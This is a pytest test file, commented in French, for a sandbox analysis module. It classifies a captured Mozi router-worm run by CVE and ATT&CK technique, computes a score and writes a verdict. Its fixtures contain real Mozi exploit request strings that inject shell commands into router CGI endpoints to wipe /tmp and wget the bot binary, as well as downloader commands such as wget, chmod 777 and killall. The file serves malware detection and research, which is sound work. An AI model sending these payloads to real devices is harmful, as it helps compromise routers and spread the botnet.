# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Couche analyste (#4574, 0.8.0) : base d'exploits fondée, inconnues jamais devinées, analyse d'un passage façon
Mozi (gk6, 08/12), preuves ATT&CK, score, verdict, chronologie, résumé compact pour gk2, API, recalcul."""
import importlib.util
import json
import re
import struct
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from sas_banc import analyste, contacts, rapport  # noqa: E402
from secubox_core.auth import require_lecture  # noqa: E402

ID = "20261208110009-6876f816"
SIGS = [  # signatures réelles du passage Mozi de gk6 (08/12), IP déjà masquées par le puits
    ("tcp", 8080, "GET /setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://<ip>/Mozi.m", 300, 260),
    ("tcp", 49152, "POST /soap.cgi?service=WANIPConn1 HTTP/1.1", 250, 210),
    ("tcp", 8443, "GET /cgi-bin/;cd${IFS}/var/tmp;rm${IFS}-rf${IFS}*;${IFS}wget${IFS}http://<ip>/Mozi.m", 240, 200),
    ("tcp", 37215, "POST /ctrlt/DeviceUpgrade_1 HTTP/1.1", 230, 190),
    ("tcp", 8080, "POST /GponForm/diag_Form?images/ HTTP/1.1", 220, 180),
    ("tcp", 81, "GET /language/Swedish${IFS}&&cd${IFS}/tmp;rm${IFS}-rf${IFS}*;wget${IFS}http://<ip>/Mozi.a", 200, 170),
    ("tcp", 5555, "POST /UD/act?1 HTTP/1.1", 150, 120),
    ("tcp", 7574, "POST /UD/act?1 HTTP/1.1", 60, 50),
    ("tcp", 52869, "POST /picsdesc.xml HTTP/1.1", 120, 100),
    ("tcp", 8080, "GET /board.cgi?cmd=cd+/tmp;wget+http://<ip>/Mozi.a", 52, 40),
    ("tcp", 9999, "\x16\x03\x01 binaire inconnu", 30, 20),
]


def _mozi(tmp_path: Path) -> tuple[dict, Path]:
    d = tmp_path / ID
    d.mkdir()
    r = {"id": ID, "duree": 90, "contacts_total": 2587, "c2_total": 1852,
         "c2_groupes": [{"proto": p, "port": po, "signature": s, "flux": f, "destinations": de,
                         "premier": f"2026-12-08T11:00:{10 + i:02d}Z", "dernier": "2026-12-08T11:01:30Z"}
                        for i, (p, po, s, f, de) in enumerate(SIGS)],
         "contacts_groupes": [{"proto": "tcp", "port": p, "destinations": n, "paquets": n * 2, "octets": n * 120,
                               "syn": n, "premier": "2026-12-08T11:00:05Z", "dernier": "2026-12-08T11:01:35Z"}
                              for p, n in ((80, 698), (8080, 573), (49152, 206), (8443, 200), (37215, 190),
                                           (81, 170), (5555, 120), (52869, 100), (23, 90), (7574, 50))]
         + [{"proto": "udp", "port": 1900, "destinations": 1, "paquets": 4, "octets": 400, "syn": 0}],
         "fichiers": [{"zone": "tmpfs", "chemin": "/tmp/.ips", "taille": 0}],
         "chronologie": {"debut": "2026-12-08T11:00:05Z", "pas_s": 1, "paquets": [5, 80, 120, 90], "syn": [1, 40, 60, 50],
                         "contacts": [1, 30, 40, 20]}}
    (d / "strace.txt").write_text(
        '17 execve("/tmp/banc/x",{"/tmp/banc/x",NULL}) = 0\n'
        '17 socket(AF_INET,SOCK_DGRAM,IPPROTO_IP) = 3\n'
        '17 bind(3,{sa_family=AF_INET,sin_port=htons(33445),sin_addr=inet_addr("0.0.0.0")},16) = 0\n'
        '17 openat(AT_FDCWD,"/tmp/.ips",O_WRONLY|O_CREAT|O_TRUNC,0644) = 4\n'
        '17 fork() = 18\n18 setsid() = 18\n'
        '18 unlink("/tmp/banc/x") = -1 EACCES\n'
        '18 sendto(3,"M-SEARCH * HTTP/1.1",19,0,{sin_addr=inet_addr("239.255.255.250")},16) = 19\n')
    return r, d


# ------------------------------------------------------------------------------------------------------- base
def test_base_chaque_cve_fondee_et_sourcee():
    kb = analyste.charger_kb()
    brut = json.loads(analyste.KB.read_text(encoding="utf-8"))
    assert "SPDX-License-Identifier: LicenseRef-CMSD-1.0" in brut["_spdx"]
    ids = set()
    for e in kb["entrees"]:
        assert e["id"] not in ids
        ids.add(e["id"])
        assert e["source"].strip() and e["nom"] and e["description"] and e["categorie"] and e["emoji"]
        assert e["confiance"] in ("documentée", "à confirmer")
        for c in e["cve"]:
            assert re.fullmatch(r"CVE-\d{4}-\d{4,7}", c)
            assert f"https://nvd.nist.gov/vuln/detail/{c}" in e["references"]
        if not e["cve"] and e["nature"] == "exploit":
            assert e["confiance"] == "à confirmer"
        for u in e["references"]:
            assert re.match(r"https://(nvd\.nist\.gov|www\.cve\.org)/", u), u
        assert all(t in analyste.TECHNIQUES for t in e["attck"])
        assert "kev" not in e  # le statut KEV vient seulement du catalogue local


def test_base_refuse_cve_sans_source(tmp_path):
    p = tmp_path / "kb.json"
    p.write_text(json.dumps({"entrees": [{"id": "x", "nature": "exploit", "motif": "^GET /x", "cve": ["CVE-2020-1234"],
                                          "source": " ", "attck": []}]}))
    with pytest.raises(ValueError):
        analyste.charger_kb(p)


@pytest.mark.parametrize("sig,attendu", [
    ("POST /ctrlt/DeviceUpgrade_1 HTTP/1.1", "huawei-hg532-deviceupgrade"),
    ("POST /GponForm/diag_Form?images/ HTTP/1.1", "dasan-gpon-diag-form"),
    ("POST /picsdesc.xml HTTP/1.1", "realtek-miniigd-picsdesc"),
    ("POST /UD/act?1 HTTP/1.1", "tr064-ud-act"),
    ("GET /cgi-bin/;cd${IFS}/var/tmp", "netgear-cgi-bin-point-virgule"),
    ("GET /setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=x", "netgear-setup-cgi"),
    ("GET /board.cgi?cmd=id", "vacron-board-cgi"),
    ("M-SEARCH * HTTP/1.1", "upnp-m-search"),
])
def test_identification(sig, attendu):
    assert analyste.identifier(analyste.charger_kb(), sig)["id"] == attendu


@pytest.mark.parametrize("sig", ["GET / HTTP/1.1", "GET /HNAP1/ HTTP/1.1", "POST /ctrlt/Autre", "?", "",
                                 "GET /index.html?x=/GponForm/diag_Form"])
def test_inconnue_reste_inconnue(sig):
    assert analyste.identifier(analyste.charger_kb(), sig) is None


# ----------------------------------------------------------------------------------------------------- analyse
def test_analyse_mozi(tmp_path):
    r, d = _mozi(tmp_path)
    a = analyste.analyser(r, d, kev={"CVE-2017-17215"})
    ids = [x["id"] for x in a["exploits"]]
    assert ids[0] == "netgear-setup-cgi" and len([x for x in a["exploits"] if x["nature"] == "exploit"]) == 9
    ud = next(x for x in a["exploits"] if x["id"] == "tr064-ud-act")
    assert ud["ports"] == [5555, 7574] and ud["flux"] == 210 and ud["cve"] == ["CVE-2016-10372"]
    hw = next(x for x in a["exploits"] if x["id"] == "huawei-hg532-deviceupgrade")
    assert hw["kev"] == ["CVE-2017-17215"] and a["mesures"]["kev"] == 1 and a["kev_connu"]
    assert a["inconnues_total"] == 1 and a["inconnues"][0]["statut"] == "signature inconnue — à identifier"
    assert a["part_inconnue"] == round(30 / 1852, 3)
    cats = {c["categorie"]: c for c in a["categories"]}
    assert set(cats) == {"routeur", "passerelle FAI", "caméra"} and cats["routeur"]["exploits"] == 5
    tids = {t["id"]: t for t in a["techniques"]}
    for t in ("T1190", "T1210", "T1595", "T1105", "T1564.001"):
        assert t in tids and tids[t]["preuves"], t
    assert "T1110" not in tids  # aucune session : pas de force brute inventée
    assert "T1070.004" not in tids  # unlink refusé (EACCES) : pas une preuve
    assert tids["T1190"]["url"] == "https://attack.mitre.org/techniques/T1190/"
    assert tids["T1564.001"]["url"] == "https://attack.mitre.org/techniques/T1564/001/"
    cles = {c["cle"] for c in a["comportements"]}
    assert {"ecoute", "demon"} <= cles
    m = a["mesures"]
    assert m["cibles_min"] == round(2587 * 60 / 4)  # fenêtre d'activité mesurée par le pcap (4 s ici)
    assert m["familles"] == 9 and m["ports_distincts"] == 11 and m["cves"] == 6
    # 35 + 25 + 10 + 15·5/6 + 15 = 97,5 → 98 (formule SCORE_FORMULE)
    assert a["score"] == 98 and a["chronologie"]["source"] == "pcap"
    assert a["verdict"].startswith("🦠 ver de routeurs : ") and "9 exploits" in a["verdict"]
    assert "3 types d'équipements visés" in a["verdict"] and "1 CVE au catalogue KEV" in a["verdict"]
    assert not re.search(r"\d{1,3}(\.\d{1,3}){3}", json.dumps(a))


def test_analyse_session_force_brute_et_commandes(tmp_path):
    r = {"id": ID, "duree": 60, "contacts_total": 0, "c2_groupes": [], "contacts_groupes": [],
         "rejeu": {"logins": 4, "commandes": ["cd /tmp; wget http://203.0.113.9/x; chmod 777 x", "killall -9 telnetd",
                                              "rm -f x"]}}
    a = analyste.analyser(r, None, kev=None)
    tids = {t["id"]: t for t in a["techniques"]}
    assert {"T1110", "T1105", "T1222.002", "T1489", "T1070.004", "T1059.004"} <= set(tids)
    assert "4 tentatives" in tids["T1110"]["preuves"][0]
    assert "<ip>" in tids["T1105"]["preuves"][0] and "203.0.113.9" not in json.dumps(a)
    assert a["mesures"]["kev"] is None and a["kev_connu"] is False
    assert a["verdict_cles"]["nature"] == "telechargeur"


def test_analyse_muette():
    a = analyste.analyser({"duree": 90}, None, kev=None)
    assert a["exploits"] == [] and a["techniques"] == [] and a["score"] == 0 and a["part_inconnue"] is None
    assert a["verdict"] == "💤 aucune activité réseau mesurée"


def test_chronologie_estimee_sans_pcap(tmp_path):
    r, _ = _mozi(tmp_path)
    del r["chronologie"]
    a = analyste.analyser(r, None, kev=None)
    assert a["chronologie"]["source"] == "estimee" and sum(a["chronologie"]["flux"]) == pytest.approx(1852, abs=12)


def test_chronologie_pcap(tmp_path):
    def paquet(t, dport, flags=0x02):
        ip = bytes([0x45, 0, 0, 40, 0, 0, 0, 0, 64, 6, 0, 0]) + bytes([10, 101, 0, 2]) + bytes([198, 51, 100, 7])
        tcp = struct.pack(">HHIIBBHHH", 40000, dport, 0, 0, 0x50, flags, 0, 0, 0)
        eth = b"\0" * 12 + b"\x08\x00"
        corps = eth + ip + tcp
        return struct.pack("<IIII", int(t), int((t % 1) * 1e6), len(corps), len(corps)) + corps
    tete = struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1)
    p = tmp_path / "flux.pcap"
    p.write_bytes(tete + paquet(1000.1, 80) + paquet(1000.5, 81) + paquet(1002.2, 80))
    ch = contacts.analyser_pcap(p)["chronologie"]
    assert ch["paquets"] == [2, 0, 1] and ch["syn"] == [2, 0, 1] and ch["contacts"] == [2, 0, 0]


# -------------------------------------------------------------------------------------------- résumé pour gk2
def test_resume_compact_borne_et_sans_ip(tmp_path):
    r, d = _mozi(tmp_path)
    a = analyste.analyser(r, d, kev={"CVE-2017-17215"})
    c = analyste.resume_compact(a, ID)
    assert set(c) <= set(analyste.ANALYSE_RESUME_CLES) and c["passage"] == ID and c["kev"] == 1
    assert c["score"] == 98 and len(c["verdict"]) <= 160 and c["verdict"].isprintable()
    assert all(re.fullmatch(r"T\d{4}(\.\d{3})?", t) for t in c["techniques"]) and len(c["techniques"]) <= 20
    assert all(re.fullmatch(r"CVE-\d{4}-\d{4,7}", x) for x in c["cves"])
    assert c["categories"]["routeur"] > 0 and c["premier"].startswith("2026-12-08T11:00")
    assert analyste.resume_compact(None) is None and analyste.resume_compact({"format": "x"}) is None


def test_resume_du_rapport_porte_l_analyse(tmp_path):
    r, d = _mozi(tmp_path)
    r["analyse"] = analyste.analyser(r, d, kev=None)
    (d / "rapport.json").write_text(json.dumps(r))
    res = rapport.resume(d)
    assert res["analyse_resume"]["verdict"].startswith("🦠") and "kev" not in res["analyse_resume"]
    corps = json.loads(rapport.enveloppe("0" * 64, {}, res))
    assert corps["resume"]["analyse_resume"] == res["analyse_resume"]


# ------------------------------------------------------------------------------------------------- recalcul, API
def test_recalcul_cli(tmp_path, capsys):
    r, d = _mozi(tmp_path)
    (d / "rapport.json").write_text(json.dumps(r))
    assert analyste.main(["--passages", str(tmp_path), "--tous"]) == 0
    assert json.loads((d / "rapport.json").read_text())["analyse"]["format"] == analyste.FORMAT
    assert "🦠 ver de routeurs" in capsys.readouterr().out
    assert analyste.main(["--passages", str(tmp_path), "../x"]) == 2
    assert analyste.main(["--passages", str(tmp_path)]) == 2


@pytest.fixture
def api(tmp_path, monkeypatch):
    spec = importlib.util.spec_from_file_location("sas_banc_api_analyste", PKG / "api" / "main.py")
    main = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(main)
    (tmp_path / "run").mkdir()
    monkeypatch.setattr(main, "PASSAGES", tmp_path)
    monkeypatch.setattr(main, "RUN", tmp_path / "run")
    main.app.dependency_overrides[require_lecture] = lambda: {"sub": "lecteur"}
    yield TestClient(main.app), tmp_path


def test_api_analyse_a_la_volee_puis_badges(api):
    c, tmp = api
    r, d = _mozi(tmp)
    r["c2_groupes"][0]["signature"] += " 198.51.100.4"
    (d / "rapport.json").write_text(json.dumps(r))
    j = c.get(f"/passages/{ID}/analyse").json()
    assert j["analyse"]["format"] == analyste.FORMAT and j["analyse"]["score"] == 98
    assert "198.51.100.4" not in json.dumps(j)
    assert "analyse" not in json.loads((d / "rapport.json").read_text())  # l'API ne réécrit jamais
    assert c.get("/passages").json()["passages"][0]["analyste"] is None
    analyste.recalculer(d, kev=None)
    b = c.get("/passages").json()["passages"][0]["analyste"]
    assert b["nature"] == "ver" and b["categorie"] == "routeur" and b["score"] == 98 and b["cves"] == 6


def test_rapport_renvoye_sans_analyse_si_gk2_ancien():
    from sas_banc import file as fi
    envois = []

    class Faux(fi.Transport):
        def __init__(self):
            pass

        def _req(self, methode, chemin, corps, maxi):
            envois.append(json.loads(corps))
            if "analyse_resume" in envois[-1].get("resume", {}):
                raise fi.Refus(f"{chemin} : HTTP 422")
            return b"{}"
    corps = rapport.enveloppe("0" * 64, {}, {"contacts": 1, "analyse_resume": {"verdict": "x", "score": 1}})
    Faux().rapport(corps)
    assert len(envois) == 2 and envois[1]["resume"] == {"contacts": 1}
    envois.clear()

    class Panne(Faux):
        def _req(self, methode, chemin, corps, maxi):
            envois.append(1)
            raise fi.Refus(f"{chemin} : HTTP 500")
    with pytest.raises(fi.Refus):
        Panne().rapport(corps)
    assert envois == [1]  # autre refus : jamais de second envoi
